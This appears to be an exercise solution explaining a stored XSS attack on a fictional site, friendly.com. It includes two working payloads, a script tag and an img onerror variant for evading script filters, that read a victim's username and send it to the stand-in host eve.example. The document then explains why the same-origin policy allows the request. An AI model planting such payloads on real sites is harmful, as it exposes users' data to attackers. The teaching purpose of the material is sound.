```markdown
Eve exploits the stored XSS in her “about me” section. She places a script in her profile that is executed by every logged-in user who views it:

```html
<script>
  const name = document.querySelector(".username").textContent; // selector found by Eve from friendly.com’s HTML
  new Image().src =
    "https://eve.example/collect?u=" + encodeURIComponent(name);
</script>
```

If `<script>` tags are filtered but other HTML/event handlers are allowed, an equivalent payload is:

```html
<img src=x onerror="
  new Image().src='https://eve.example/collect?u='+
  encodeURIComponent(document.querySelector('.username').textContent)
">
```

When a logged-in victim visits Eve’s profile, the payload runs in the victim’s browser in the `friendly.com` origin. Therefore it can read the victim’s own username from the corner of the page, even though that username is not otherwise visible to other users. The script then sends the username to Eve’s server as a query parameter. Eve’s server logs each request, so Eve learns the usernames of the users who visited her profile. The outbound request to Eve’s server is allowed because the same-origin policy restricts reading responses from another origin, not sending requests to it; using an image avoids needing CORS at all.
```
